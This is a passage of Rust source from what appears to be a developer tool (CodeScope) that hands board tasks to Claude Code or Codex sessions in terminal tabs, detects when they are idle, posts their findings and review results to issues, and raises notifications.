                    Some(launch.title),
                    Some(launch.command.into()),
                    Some(launch.agent_id.into()),
                    None,
                    None,
                    window,
                    cx,
                )?;
                this.hide_session_tab(&row, window, cx);
                Some(row)
            }),
        }
    }

    fn hide_session_tab(&mut self, row: &str, window: &mut Window, cx: &mut Context<Self>) {
        if let Some((group, tab)) = self.tab_of_session(row) {
            self.hide_tab(group, tab, window, cx);
        }
    }

    pub(super) fn keeping_focus<T>(
        &mut self,
        window: &mut Window,
        cx: &mut Context<Self>,
        open: impl FnOnce(&mut Self, &mut Window, &mut Context<Self>) -> T,
    ) -> T {
        let before = self.groups.get(self.focused_group).and_then(|g| g.active()).map(|t| t.id);
        let focused = window.focused(cx);
        let opened = open(self, window, cx);
        if let Some((group, tab)) = before.and_then(|id| self.tab_by_id(id)) {
            self.activate_tab(group, tab, window, cx);
        }
        if let Some(focused) = focused {
            focused.focus(window);
        }
        opened
    }

    fn tabs_on(&self, path: &Path) -> Vec<&super::Tab> {
        let wanted = path.to_string_lossy();
        self.groups
            .iter()
            .flat_map(|g| g.tabs.iter())
            .filter(|t| t.remote_project_id.is_none())
            .filter(|t| {
                t.working_directory
                    .as_deref()
                    .is_some_and(|wd| paths_match(&wd.to_string_lossy(), &wanted))
            })
            .collect()
    }

    fn round_tabs(&self, path: &Path, agent: Option<&str>, cx: &App) -> Vec<&super::Tab> {
        let tabs = self.dispatch_tabs(path, cx);
        let others: Vec<&super::Tab> = tabs
            .iter()
            .copied()
            .filter(|tab| runs_another_agent(tab.agent_profile_id.as_deref(), agent))
            .collect();
        let states = self.tab_states(&others, path, cx);
        let passed: HashSet<u64> = others
            .iter()
            .zip(states)
            .filter(|(tab, state)| {
                let probed = (*state, self.turn(tab), tab.terminal.read(cx).typed_since_submit());
                passed_over(tab.agent_profile_id.as_deref(), agent, probed)
            })
            .map(|(tab, _)| tab.id)
            .collect();
        tabs.into_iter().filter(|tab| !passed.contains(&tab.id)).collect()
    }

    fn tab_states(&self, tabs: &[&super::Tab], path: &Path, cx: &App) -> Vec<TabAtHandover> {
        if tabs.is_empty() {
            return Vec::new();
        }
        let wanted = path.to_string_lossy();
        let (table, names) = process_tree::named_process_table();
        let sessions = live_session::default_sessions_dir();
        tabs.iter()
            .map(|tab| {
                let terminal = tab.terminal.read(cx);
                let shell = terminal.child_pid();
                let running = running_under(shell, &table);
                let agent = running.as_deref().and_then(|running| {
                    let claude = sessions.as_deref().and_then(|sessions| {
                        live_session::process_for_pids(sessions, running, &wanted)
                    });
                    match claude {
                        Some(claude) => Some((claude.pid, claude.reports_idle())),
                        None if tab.agent_id == Some(AgentId::Codex) => codex_in(running, &names)
                            .map(|pid| (pid, idle_after(self.turn(tab)))),
                        None => None,
                    }
                });
                let relaunched = self.claude_updates.relaunched_at(tab.id);
                let launched_lately = tab.spawned_instant.elapsed() < LAUNCH_GRACE
                    || relaunched.is_some_and(|at| at.elapsed() < LAUNCH_GRACE);
                tab_at_handover(&TabProbe {
                    restarting: self.claude_updates.is_restarting(tab.id),
                    launched_lately,
                    shell_gone: shell_gone(shell, &table),
                    running: running.as_deref(),
                    idle: agent.and_then(|(_, idle)| idle),
                    stopped: agent.is_some_and(|(pid, _)| process_tree::is_stopped(pid)),
                    typed: terminal.typed_since_submit(),
                })
            })
            .collect()
    }

    /// Where a task for the worktree at `path` goes: into a tab where Claude Code or Codex waits
    /// for a prompt; else to the round's `session`, resumed at the shell its agent left in its
    /// tab or in its reopened tab; else into a new tab once nothing runs there; or nowhere yet,
    /// with the reason. A tab started with another agent profile than `wanted` doesn't count
    /// once nothing works there.
    fn handover_target(
        &self,
        path: &Path,
        wanted: Option<&str>,
        session: Option<&str>,
        cx: &App,
    ) -> HandoverTarget {
        let on_path = self.round_tabs(path, wanted, cx);
        let resume =
            session.zip(wanted).and_then(|(row, wanted)| self.resumable(row, wanted, path));
        let rows: Vec<(&str, bool)> = on_path
            .iter()
            .map(|tab| (tab.session_id.as_str(), tab.terminal.read(cx).typed_since_submit()))
            .collect();
        let recorded = recorded_at(resume.as_ref().map(|r| (r.row.as_str(), r.closed)), &rows);
        match (handover_to(&self.tab_states(&on_path, path, cx), recorded), resume) {
            (Handover::Type(index), _) => HandoverTarget::Session(Reach::Type {
                terminal: on_path[index].terminal.clone(),
                row: on_path[index].session_id.clone(),
            }),
            (Handover::ResumeIn(index), Some(resume)) => HandoverTarget::Session(Reach::ResumeIn {
                terminal: on_path[index].terminal.clone(),
                resume,
            }),
            (Handover::Reopen, Some(resume)) => HandoverTarget::Session(Reach::Reopen(resume)),
            (Handover::Wait(hold), _) => HandoverTarget::Wait(hold),
            _ => HandoverTarget::NewTab,
        }
    }

    /// The session `row` resumed with agent `wanted`, when it ran in the worktree at `path`: an
    /// agent keeps its transcripts per folder, and a pool worktree's earlier sessions are another
    /// item's.
    fn resumable(&self, row: &str, wanted: &str, path: &Path) -> Option<Resume> {
        let profile = self.agent_registry.get_by_id(wanted)?;
        let session = self.lookup_session_by_id(row)?;
        if !paths_match(&session.worktree_path, &path.to_string_lossy()) {
            return None;
        }
        resume_of(session, profile, has_transcript)
    }

    fn submit_line(terminal: &Entity<TerminalView>, line: String, cx: &mut Context<Self>) {
        let terminal = terminal.downgrade();
        cx.spawn(async move |_, cx| {
            let _ = terminal.update(cx, |term, _| term.write_input(line.into_bytes()));
            cx.background_executor().timer(SUBMIT_AFTER_TYPING).await;
            let _ = terminal.update(cx, |term, _| term.write_input(&b"\r"[..]));
        })
        .detach();
    }

    fn read_board(&self, board_url: &str) -> Option<(&Board, ColumnMapping)> {
        let board = self.board.reads_by_url.get(board_url)?.last_good.as_ref()?;
        let settings = self.settings.boards.iter().find(|b| b.url == board_url)?;
        Some((board, effective_mapping(board, &settings.columns)))
    }

    /// Post the findings of every research round whose sessions are done, or tell the session
    /// what to fix first while the item is still in Researching.
    pub(crate) fn collect_findings(&mut self, cx: &mut Context<Self>) {
        let records = self.dispatch_records(cx);
        let awaiting: HashSet<RoundKey> = records
            .iter()
            .filter(|(_, _, _, record)| record.awaits_findings())
            .map(|(_, _, _, record)| round_key(record))
            .collect();
        let state = &mut self.board.dispatch;
        state.reminders.retain(|key, _| awaiting.contains(key));
        state.post_errors.retain(|key, _| awaiting.contains(key));
        state.findings_announced.retain(|key| awaiting.contains(key));
        let held_before = std::mem::take(&mut state.findings_held);

        let placed = records.into_iter().filter_map(|(_, path, _, r)| Some((path?, r)));
        for (path, record) in placed {
            let key = round_key(&record);
            let state = &self.board.dispatch;
            let waiting_to_retry = state
                .post_errors
                .get(&key)
                .is_some_and(|(at, _)| at.elapsed() < POST_RETRY);
            if !awaiting.contains(&key) || state.posting.contains(&key) || waiting_to_retry {
                continue;
            }
            let Some((board, mapping)) = self.read_board(&record.board_url) else {
                continue;
            };
            let researching = board
                .items
                .iter()
                .find(|item| item.id == record.item_id)
                .and_then(|item| board.role_of(item, &mapping))
                == Some(ColumnRole::Researching);
            let board = board.clone();
            let Some(file) = read_findings(&path) else {
                continue;
            };
            let remind = match self.session_at(&path, record.agent.as_deref(), cx) {
                SessionAt::Working => continue,
                SessionAt::Held(by) => {
                    self.board.dispatch.findings_held.insert(key, by);
                    continue;
                }
                SessionAt::Done(_) if !researching => Remind::Nothing,
                SessionAt::Done(remind) => remind,
            };
            match file.check() {
                Ok((text, findings)) => {
                    let body = comment_body(text, &findings, record.kind);
                    let posting = Posting {
                        points: findings.decision_points.clone(),
                        record,
                        path,
                        outcome: findings.outcome(),
                    };
                    self.post_findings(posting, body, board, mapping, cx);
                }
                Err(problems) => {
                    self.remind(&record, &path, file.stamp, remind, &problems, cx);
                }
            }
        }
        if self.board.dispatch.findings_held != held_before {
            cx.notify();
        }
    }

    fn session_at(&self, path: &Path, agent: Option<&str>, cx: &App) -> SessionAt {
        let tabs = self.round_tabs(path, agent, cx);
        let states = self.tab_states(&tabs, path, cx);
        let probed: Vec<(TabAtHandover, Turn)> = tabs
            .iter()
            .zip(states)
            .map(|(tab, state)| (state, self.turn(tab)))
            .collect();
        match findings_gate(&probed) {
            FindingsGate::Wait => SessionAt::Working,
            FindingsGate::Held(by) => SessionAt::Held(by),
            FindingsGate::Settled(RemindBy::Typing(index)) => {
                SessionAt::Done(Remind::Typing(tabs[index].terminal.clone()))
            }
            FindingsGate::Settled(RemindBy::Notice) => SessionAt::Done(Remind::Notice),
        }
    }

    fn turn(&self, tab: &super::Tab) -> Turn {
        let snapshot = tab.adopted_session_id.as_deref().and_then(|sid| self.telemetry_for(sid));
        snapshot.map_or(Turn::Unknown, |snap| turn_of(snap.state, snap.quiet_timeout))
    }

    fn telemetry_at(
        &self,
        path: &Path,
        agent: Option<&str>,
        cx: &App,
    ) -> Option<TelemetrySnapshot> {
        self.round_session(path, agent, cx).map(|(_, snapshot)| snapshot)
    }

    fn round_session(
        &self,
        path: &Path,
        agent: Option<&str>,
        cx: &App,
    ) -> Option<(String, TelemetrySnapshot)> {
        self.round_tabs(path, agent, cx).into_iter().find_map(|tab| {
            let sid = tab.adopted_session_id.as_deref()?;
            Some((sid.to_string(), self.telemetry_for(sid)?))
        })
    }

    fn look_at<'a>(&self, sid: &str, snapshot: &'a TelemetrySnapshot) -> Look<'a> {
        let title = self.claude_title_watches.get(sid).and_then(TitleWatch::turn);
        let subagents_written = match self.telemetry_tails.get(sid) {
            Some(super::AgentTail::Claude(tail)) if title.is_none() && is_mid_turn(snapshot) => {
                subagents_written(&tail.path)
            }
            _ => None,
        };
        Look { snapshot: Some(snapshot), title, subagents_written }
    }

    fn bell_target_at(&self, path: &Path, agent: Option<&str>) -> Option<NotificationTarget> {
        let tabs = self.tabs_on(path);
        let own = tabs
            .iter()
            .find(|tab| !runs_another_agent(tab.agent_profile_id.as_deref(), agent));
        own.or(tabs.first()).map(|tab| NotificationTarget::Tab(tab.title.clone()))
    }

    fn round_tab_at(&self, path: &Path, agent: Option<&str>) -> Option<(usize, usize)> {
        let wanted = path.to_string_lossy();
        self.groups.iter().enumerate().find_map(|(group_idx, group)| {
            let tab_idx = group.tabs.iter().position(|tab| {
                tab.remote_project_id.is_none()
                    && tab
                        .working_directory
                        .as_deref()
                        .is_some_and(|wd| paths_match(&wd.to_string_lossy(), &wanted))
                    && !runs_another_agent(tab.agent_profile_id.as_deref(), agent)
            })?;
            Some((group_idx, tab_idx))
        })
    }

    fn remind(
        &mut self,
        record: &WorktreeDispatch,
        path: &Path,
        file: FileStamp,
        remind: Remind,
        problems: &[Problem],
        cx: &mut Context<Self>,
    ) {
        let reminders = &mut self.board.dispatch.reminders;
        let reminder = reminders.entry(round_key(record)).or_default();
        let due = reminder.note(problems, file, !matches!(remind, Remind::Nothing));
        cx.notify();
        if !due {
            return;
        }
        let listed = &reminder.problems;
        let notice = Notice {
            title: format!("Findings on #{} can't be posted yet", record.number),
            detail: format!("{listed}. Fix {FINDINGS_FILE}, or have its session fix it."),
        };
        let item = (record.board_url.as_str(), record.number);
        self.log_item_error(item, &notice.title, &notice.detail);
        let at = (path, record.agent.as_deref());
        self.send_reminder(remind, problems_message(problems), notice, at, cx);
    }

    fn remind_reply(
        &mut self,
        record: &WorktreeDispatch,
        path: &Path,
        file: FileStamp,
        remind: Remind,
        problems: &[Problem],
        cx: &mut Context<Self>,
    ) {
        let Some(watch) = self.board.dispatch.watches.get_mut(&record.item_id) else {
            return;
        };
        let reminder = watch.reply_reminder.get_or_insert_with(Reminder::default);
        let due = reminder.note(problems, file, !matches!(remind, Remind::Nothing));
        cx.notify();
        if !due {
            return;
        }
        let listed = &reminder.problems;
        let notice = Notice {
            title: format!("The reply on #{} can't be posted yet", record.number),
            detail: format!("{listed}. Fix {REPLY_FILE}, or have its session fix it."),
        };
        let item = (record.board_url.as_str(), record.number);
        self.log_item_error(item, &notice.title, &notice.detail);
        let at = (path, record.agent.as_deref());
        self.send_reminder(remind, reply_problems_message(problems), notice, at, cx);
    }

    fn send_reminder(
        &mut self,
        remind: Remind,
        message: String,
        notice: Notice,
        (path, agent): (&Path, Option<&str>),
        cx: &mut Context<Self>,
    ) {
        match remind {
            Remind::Typing(terminal) => Self::submit_line(&terminal, message, cx),
            Remind::Notice => {
                let Notice { title, detail } = notice;
                self.push_toast(ToastKind::Err, title.clone(), Some(detail.clone().into()), cx);
                let bell_target = self.bell_target_at(path, agent);
                let kind = NotificationKind::SessionWaiting;
                self.ring_away(Attention::NeedsYou, kind, title, detail, bell_target, cx);
            }
            Remind::Nothing => {}
        }
    }

    fn post_findings(
        &mut self,
        posting: Posting,
        body: String,
        board: Board,
        mapping: ColumnMapping,
        cx: &mut Context<Self>,
    ) {
        let record = &posting.record;
        let item_id = record.item_id.clone();
        let content_id = record.content_id.clone();
        let since = record.trigger_at.clone();
        let api = self.board_api(&record.board_url);
        self.board.dispatch.posting.insert(round_key(record));
        cx.notify();

        cx.spawn(async move |this, cx| {
            let result = cx
                .background_spawn(async move {
                    let failed = |err: anyhow::Error| format!("{err:#}");
                    let api = api?;
                    let before =
                        api.before_posting(&item_id, &content_id, &since, &body).map_err(failed)?;
                    let url = match before.posted {
                        Some(url) => url,
                        None => api.add_comment(&content_id, &body).map_err(failed)?.url,
                    };
                    let role = before
                        .column_id
                        .as_deref()
                        .and_then(|id| board.role_of_column(id, &mapping));
                    let move_error = if !moves_to_needs_decision(role) {
                        None
                    } else {
                        match mapped_column(&board, &mapping, ColumnRole::NeedsDecision) {
                            Some(column) => api
                                .move_item(&board, &item_id, &column.id)
                                .map_err(failed)
                                .err(),
                            None => Some("the board has no Needs decision column".to_string()),
                        }
                    };
                    Ok::<_, String>(Posted { url, move_error })
                })
                .await;
            let _ = this.update(cx, |this, cx| this.finish_posting(posting, result, cx));
        })
        .detach();
    }

    fn finish_posting(
        &mut self,
        posting: Posting,
        result: Result<Posted, String>,
        cx: &mut Context<Self>,
    ) {
        let Posting {
            record,
            path,
            outcome,
            points,
        } = posting;
        let key = round_key(&record);
        self.board.dispatch.posting.remove(&key);
        cx.notify();
        let Posted { url, move_error } = match result {
            Ok(posted) => posted,
            Err(message) => {
                let text = format!("Couldn't post the findings: {message}");
                let error = PostError {
                    state: CardState::CouldntPostFindings,
                    text: text.clone(),
                };
                let before = self.board.dispatch.post_errors.insert(key, (Instant::now(), error));
                let title = format!("Couldn't post the findings of #{}", record.number);
                if before.as_ref().is_none_or(|(_, before)| before.text != text) {
                    self.log_item_error((&record.board_url, record.number), &title, &message);
                }
                if before.is_none() {
                    self.push_toast(ToastKind::Err, title, Some(message.into()), cx);
                }
                return;
            }
        };

        let first_news = self.board.dispatch.findings_announced.insert(key.clone());
        let posted = PostedFindings {
            outcome,
            comment_url: url,
        };
        if outcome == Outcome::DecisionPoints {
            let discussion = Discussion {
                points,
                answers: Vec::new(),
            };
            self.board.dispatch.discussions.insert(record.content_id.clone(), discussion);
        }
        let saved = ProjectsConfig::load(&self.paths)
            .map_err(|err| format!("{err:#}"))
            .and_then(|mut next| {
                if record_posted_findings(&mut next, &record.item_id, &record.trigger_at, posted) {
                    next.save(&self.paths).map_err(|err| format!("{err:#}"))?;
                }
                Ok(next)
            });
        match saved {
            Ok(next) => {
                self.projects = next.clone();
                self.sidebar.update(cx, |sidebar, cx| {
                    sidebar.replace_projects(next);
                    cx.notify();
                });
            }
            Err(err) => {
                let what = format!("Findings on #{} posted, but not saved", record.number);
                self.log_item_error((&record.board_url, record.number), &what, &err);
                let error = PostError {
                    state: CardState::FindingsNotSaved,
                    text: format!("Findings posted, not saved: {err}"),
                };
                self.board.dispatch.post_errors.insert(key, (Instant::now(), error));
            }
        }
        if let Some(err) = &move_error {
            let what = format!("Couldn't move #{} to Needs decision", record.number);
            self.log_item_error((&record.board_url, record.number), &what, err);
        }
        if !first_news && move_error.is_none() {
            return;
        }

        let title = format!("Findings on #{}", record.number);
        let next_step = findings_next_step(outcome, record.kind);
        let detail = match &move_error {
            Some(err) => format!("{next_step} Couldn't move it to Needs decision: {err}"),
            None => next_step.to_string(),
        };
        let kind = if move_error.is_some() {
            ToastKind::Err
        } else {
            ToastKind::Ok
        };
        self.push_toast(kind, title.clone(), Some(detail.clone().into()), cx);
        let bell_target = self.bell_target_at(&path, record.agent.as_deref());
        let kind = NotificationKind::SessionReady;
        self.ring_away(Attention::Findings, kind, title, detail, bell_target, cx);
        cx.notify();
    }

    /// Keep `record` on its worktree row in `projects.json`, read fresh so changes made since
    /// stay.
    fn save_record(
        &mut self,
        project_id: &str,
        path: &Path,
        branch: &str,
        record: WorktreeDispatch,
        cx: &mut Context<Self>,
    ) -> Result<(), String> {
        let path = path.to_string_lossy();
        let mut next = ProjectsConfig::load(&self.paths).map_err(|err| format!("{err:#}"))?;
        if !record_dispatch(&mut next, project_id, &path, branch, record) {
            return Err("the project no longer tracks the worktree".to_string());
        }
        next.save(&self.paths).map_err(|err| format!("{err:#}"))?;
        self.projects = next.clone();
        self.sidebar.update(cx, |sidebar, cx| {
            sidebar.replace_projects(next);
            cx.notify();
        });
        Ok(())
    }

    /// [`Self::save_record`] for a dispatch that holds the worktree at `path`, else for one whose
    /// pool worktree went to another item.
    fn save_any_record(
        &mut self,
        project_id: &str,
        path: Option<&Path>,
        branch: &str,
        record: WorktreeDispatch,
        cx: &mut Context<Self>,
    ) -> Result<(), String> {
        if let Some(path) = path {
            return self.save_record(project_id, path, branch, record, cx);
        }
        self.edit_projects(|config| Ok(record_parked(config, project_id, record)), cx)?
            .then_some(())
            .ok_or_else(|| "the project no longer keeps the dispatch".to_string())
    }

    /// Edit `projects.json` as reloaded from disk and show the result; what `edit` returned.
    fn edit_projects(
        &mut self,
        edit: impl FnOnce(&mut ProjectsConfig) -> anyhow::Result<bool>,
        cx: &mut Context<Self>,
    ) -> Result<bool, String> {
        let (next, edited) = ProjectsConfig::reload_and_edit(self.paths.as_ref(), edit)
            .map_err(|err| format!("{err:#}"))?;
        self.projects = next.clone();
        self.sidebar.update(cx, |sidebar, cx| {
            sidebar.note_worktree_edit();
            sidebar.replace_projects(next);
            cx.notify();
        });
        Ok(edited)
    }

    fn dispatch_record(
        &self,
        item_id: &str,
        cx: &App,
    ) -> Option<(String, Option<PathBuf>, Option<String>, WorktreeDispatch)> {
        self.dispatch_records(cx)
            .into_iter()
            .find(|(_, _, _, r)| r.item_id == item_id)
    }

    fn board_and_mapping(&self, board_url: &str) -> Option<(&Board, ColumnMapping)> {
        let board = self.board.reads_by_url.get(board_url)?.last_good.as_ref()?;
        let settings = self.settings.boards.iter().find(|b| b.url == board_url)?;
        Some((board, effective_mapping(board, &settings.columns)))
    }

    /// The role of the column `item_id` is in, on the last good read of `board_url`.
    fn item_role(&self, board_url: &str, item_id: &str) -> Option<ColumnRole> {
        let (board, mapping) = self.board_and_mapping(board_url)?;
        let item = board.items.iter().find(|item| item.id == item_id)?;
        board.role_of(item, &mapping)
    }

    /// The board at `board_url` and the id of its column with `role`, to move an item into.
    fn column_target(&self, board_url: &str, role: ColumnRole) -> Option<(Board, String)> {
        let (board, mapping) = self.board_and_mapping(board_url)?;
        let column = mapped_column(board, &mapping, role)?;
        Some((board.clone(), column.id.clone()))
    }

    /// Follow each dispatched session mid-turn, and ring once when one waits, or may be waiting,
    /// for the user.
    pub(crate) fn watch_attention(&mut self, cx: &mut Context<Self>) {
        let now = Instant::now();
        let records = self.dispatch_records(cx);
        self.board
            .dispatch
            .stalls
            .retain(|id, _| {
                records.iter().any(|(_, path, _, r)| path.is_some() && r.item_id == *id)
            });
        for (path, record) in records.into_iter().filter_map(|(_, path, _, r)| Some((path?, r))) {
            let agent = record.agent.as_deref();
            let session = self.round_session(&path, agent, cx);
            let look = session
                .as_ref()
                .map(|(sid, snapshot)| self.look_at(sid, snapshot))
                .unwrap_or_default();
            let stall = self.board.dispatch.stalls.entry(record.item_id.clone()).or_default();
            stall.observe(look, now);
            let Some(waiting) = stall.ring(now) else {
                continue;
            };
            let bell_target = self.bell_target_at(&path, agent);
            let (title, detail) = waiting_bell(waiting, record.number, &record.title);
            let (attention, kind) = (Attention::MayBeWaiting, NotificationKind::SessionWaiting);
            match waiting {
                Waiting::Maybe(_) => {
                    self.ring_away(attention, kind, title, detail, bell_target, cx);
                }
                Waiting::Certainly(_) => {
                    self.ring_bell(attention, kind, title, detail, bell_target, cx);
                }
            }
        }
    }

    /// Ring the bell, and show an OS toast too while CodeScope isn't the active window, unless
    /// the user turned off notifying about `attention`. Only the bell entry opens the tab.
    fn ring_away(
        &mut self,
        attention: Attention,
        kind: NotificationKind,
        title: impl Into<SharedString>,
        detail: impl Into<SharedString>,
        bell_target: Option<NotificationTarget>,
        cx: &mut Context<Self>,
    ) {
        let (title, detail) = (title.into(), detail.into());
        if !self.window_active_cached && self.settings.notify.wants(attention) {
            let (toast_title, toast_detail) = (title.clone(), detail.clone());
            cx.background_executor()
                .spawn(async move {
                    crate::idle_notifier::fire_os_notification(&toast_title, &toast_detail);
                })
                .detach();
        }
        self.ring_bell(attention, kind, title, detail, bell_target, cx);
    }

    fn ring_bell(
        &mut self,
        attention: Attention,
        kind: NotificationKind,
        title: impl Into<SharedString>,
        detail: impl Into<SharedString>,
        bell_target: Option<NotificationTarget>,
        cx: &mut Context<Self>,
    ) {
        if self.settings.notify.wants(attention) {
            self.push_notification(kind, title, detail, bell_target, cx);
        }
    }

    /// Follow the session of every round, and watch the pull request of every implementation and
    /// review round, and of research on an item that has one: read it; report it on the issue
    /// once per round, an implementation's as soon as it is open and a review's once its session
    /// is done; then move the item to In review once it is ready. Ring the bell when a session
    /// stopped without a result.
    pub(crate) fn watch_pull_requests(&mut self, cx: &mut Context<Self>) {
        let records = self.dispatch_records(cx);
        self.board
            .dispatch
            .watches
            .retain(|id, _| records.iter().any(|(_, _, _, r)| r.item_id == *id));
        for (_, path, branch, record) in records {
            let Some(branch) = branch else {
                continue;
            };
            let role = self.item_role(&record.board_url, &record.item_id);
            let session = path
                .as_deref()
                .and_then(|path| self.telemetry_at(path, record.agent.as_deref(), cx))
                .map(|snapshot| (super::notified_state(&snapshot), snapshot.turn_count));
            let claude = session.is_some();
            let seen_from_start = self.board.dispatch.seen_from_start.contains(&round_key(&record));
            let watch = self
                .board
                .dispatch
                .watches
                .entry(record.item_id.clone())
                .or_default();
            watch.follow(&record.trigger_at, seen_from_start);
            watch.track(session);
            let posted = record.pull_request.as_ref().or(watch.reported.as_ref());
            let forwards = takes_handovers(&record, watch);
            let reported_at = posted.and_then(|p| p.reported_at.as_deref());
            let comments_from = round_comments_since(&record, reported_at)
                .filter(|_| forwards)
                .map(String::from);
            let read = watches_pull_request(&record) && watch.read_due(role, posted.is_some());
            watch.reading |= read;
            let found = watch
                .pull_request
                .clone()
                .filter(|pr| pr.state == PullRequestState::Open);
            let report = found
                .clone()
                .filter(|_| posted.is_none() && !watch.reporting && retry_due(&watch.report_error));
            let reported = match record.round {
                Round::Implementation => true,
                Round::Review => review_round(&record, watch).report_url.is_some(),
                Round::Research => false,
            };
            let move_it = reported
                && posted.is_some_and(|p| !p.in_review)
                && found.is_some_and(|pr| moves_to_in_review(&pr, role))
                && !watch.moving
                && retry_due(&watch.move_error);
            watch.moving |= move_it;
            let ring = record.round == Round::Implementation
                && !rests(role)
                && watch.waits_for_you()
                && watch.ring_once(watch.idle_since);
            if read {
                self.read_pull_request(&record, branch, comments_from, cx);
            }
            if let Some(pr) = report {
                self.report_pull_request(&record, pr, cx);
            }
            if move_it {
                self.move_to_in_review(&record, cx);
            }
            let Some(path) = path else {
                continue;
            };
            if ring {
                let bell_target = self.bell_target_at(&path, record.agent.as_deref());
                self.ring_away(
                    Attention::NeedsYou,
                    NotificationKind::SessionWaiting,
                    format!("#{} waits for you", record.number),
                    "Implementation stopped without a pull request.",
                    bell_target,
                    cx,
                );
            }
            if record.round == Round::Review {
                self.check_review_round(&record, &path, claude, rests(role), cx);
            }
            if record.awaits_findings() && !rests(role) {
                self.check_research_round(&record, &path, claude, cx);
            }
        }
    }

    /// Ring once per stop of a research round whose sessions are done without a findings file;
    /// the card says so until the file is written or the session works again.
    fn check_research_round(
        &mut self,
        record: &WorktreeDispatch,
        path: &Path,
        claude: bool,
        cx: &mut Context<Self>,
    ) {
        let agent = record.agent.as_deref();
        let session = if read_findings(path).is_some() {
            ResearchSession::NoStop
        } else {
            match self.session_at(path, agent, cx) {
                SessionAt::Working | SessionAt::Held(_) => ResearchSession::NoStop,
                SessionAt::Done(remind) if claude || matches!(remind, Remind::Typing(_)) => {
                    ResearchSession::Followed
                }
                SessionAt::Done(_) => ResearchSession::Settled,
            }
        };
        let gone = self.round_tab_at(path, agent).is_none();
        let Some(watch) = self.board.dispatch.watches.get_mut(&record.item_id) else {
            return;
        };
        let before = watch.research_stop;
        let ring = watch.note_research(session, gone);
        if watch.research_stop != before {
            cx.notify();
        }
        if !ring {
            return;
        }
        let (detail, bell_target) = if gone {
            let card = NotificationTarget::BoardItem {
                board_url: record.board_url.clone(),
                item_id: record.item_id.clone(),
            };
            ("Research stopped without findings, and its tab is closed.", Some(card))
        } else {
            ("Research stopped without findings.", self.bell_target_at(path, agent))
        };
        self.ring_away(
            Attention::NeedsYou,
            NotificationKind::SessionWaiting,
            format!("#{} waits for you", record.number),
            detail,
            bell_target,
            cx,
        );
    }

    fn check_review_round(
        &mut self,
        record: &WorktreeDispatch,
        path: &Path,
        claude: bool,
        parked: bool,
        cx: &mut Context<Self>,
    ) {
        let Some(watch) = self.board.dispatch.watches.get(&record.item_id) else {
            return;
        };
        let review = review_round(record, watch);
        let due = review.report_url.is_none()
            && !watch.ending_review
            && retry_due(&watch.review_end_error);
        let open = watch.pull_request.clone().filter(|pr| pr.state == PullRequestState::Open);
        let Some(pr) = open.filter(|_| due) else {
            return;
        };
        let file = read_reply(path).filter(|_| review.reply_url.is_none());
        let reply = file.as_ref().map(|file| file.reply());
        let gate = self.session_at(path, record.agent.as_deref(), cx);
        let Some(watch) = self.board.dispatch.watches.get_mut(&record.item_id) else {
            return;
        };
        let settled = matches!(&gate, SessionAt::Done(remind)
            if !claude && !matches!(remind, Remind::Typing(_)));
        if settled {
            watch.settled_since.get_or_insert_with(Instant::now);
        } else {
            watch.settled_since = None;
        }
        let stop_checked = watch.stopped_without_result();
        let (session, remind) = match gate {
            SessionAt::Working => (ReviewSession::Working, Remind::Nothing),
            SessionAt::Held(by) => (ReviewSession::Held(by), Remind::Nothing),
            SessionAt::Done(remind) if settled => (ReviewSession::Settled { stop_checked }, remind),
            SessionAt::Done(remind) => {
                let session = ReviewSession::Claude {
                    stopped_after_work: watch.stopped_after_work(),
                    stop_checked,
                };
                (session, remind)
            }
        };
        let broken = matches!(reply, Some(Err(_)));
        let step = review_step(&pr, &review, reply, session, parked);
        let held = match step {
            ReviewStep::Held(by) => Some(by),
            _ => None,
        };
        if watch.review_held != held || (!broken && watch.reply_reminder.is_some()) {
            watch.review_held = held;
            if !broken {
                watch.reply_reminder = None;
            }
            cx.notify();
        }
        match step {
            ReviewStep::FixReply(problems) => {
                if let Some(file) = file {
                    self.remind_reply(record, path, file.stamp, remind, &problems, cx);
                }
            }
            ReviewStep::End {
                reply,
                check_threads,
            } => self.end_review_round(record, pr, reply, check_threads, cx),
            ReviewStep::Wait | ReviewStep::Held(_) => {}
        }
    }

    fn end_review_round(
        &mut self,
        record: &WorktreeDispatch,
        pr: PullRequest,
        reply: Option<String>,
        check_threads: bool,
        cx: &mut Context<Self>,
    ) {
        let Some(watch) = self.board.dispatch.watches.get_mut(&record.item_id) else {
            return;
        };
        watch.ending_review = true;
        let stop = watch.review_stop();
        cx.notify();
        let key = round_key(record);
        let end = ReviewEnd {
            api: self.board_api(&record.board_url),
            item_id: record.item_id.clone(),
            content_id: record.content_id.clone(),
            kind: record.kind,
            since: record.trigger_at.clone(),
            pr: pr.clone(),
            start_head: record.review.as_ref().and_then(|r| r.start_head.clone()),
            reply,
            check_threads,
        };
        cx.spawn(async move |this, cx| {
            let ended = cx.background_spawn(async move { post_review_end(&end) }).await;
            let _ = this.update(cx, |this, cx| {
                this.finish_review_round(key, stop, pr, ended, cx);
            });
        })
        .detach();
    }

    fn finish_review_round(
        &mut self,
        key: RoundKey,
        stop: Option<Instant>,
        pr: PullRequest,
        ended: ReviewEnded,
        cx: &mut Context<Self>,
    ) {
        let current = self.dispatch_record(&key.0, cx).filter(|(_, _, _, r)| round_key(r) == key);
        let parked = current
            .as_ref()
            .is_some_and(|(_, _, _, r)| rests(self.item_role(&r.board_url, &r.item_id)));
        let Some(watch) = self.board.dispatch.watches.get_mut(&key.0) else {
            return;
        };
        watch.ending_review = false;
        cx.notify();
        let Some((project_id, path, branch, mut record)) = current else {
            return;
        };
        let ReviewEnded {
            reply_url,
            report_url,
        } = ended;
        if reply_url.is_some() {
            watch.review_reply_url.clone_from(&reply_url);
            if let Some(Err(err)) = path.as_deref().map(clear_reply) {
                eprintln!("warning: couldn't remove {REPLY_FILE}: {err:#}");
            }
        }
        let report_url = match report_url {
            Ok(Some(url)) => {
                watch.review_end_error = None;
                watch.review_report_url = Some(url.clone());
                Some(url)
            }
            Ok(None) => {
                watch.review_end_error = None;
                watch.stop_without_result = stop;
                let ring = !parked && watch.review_stop() == stop && watch.ring_once(stop);
                if ring {
                    let agent = record.agent.as_deref();
                    let bell_target = path.as_deref().and_then(|p| self.bell_target_at(p, agent));
                    self.ring_away(
                        Attention::NeedsYou,
                        NotificationKind::SessionWaiting,
                        format!("#{} waits for you", record.number),
                        "Review stopped without a push or a reply.",
                        bell_target,
                        cx,
                    );
                }
                None
            }
            Err(message) => {
                let before = watch.review_end_error.replace((Instant::now(), message.clone()));
                let title = format!("Couldn't report the review of #{}", record.number);
                if before.as_ref().is_none_or(|(_, before)| *before != message) {
                    self.log_item_error((&record.board_url, record.number), &title, &message);
                }
                if before.is_none() {
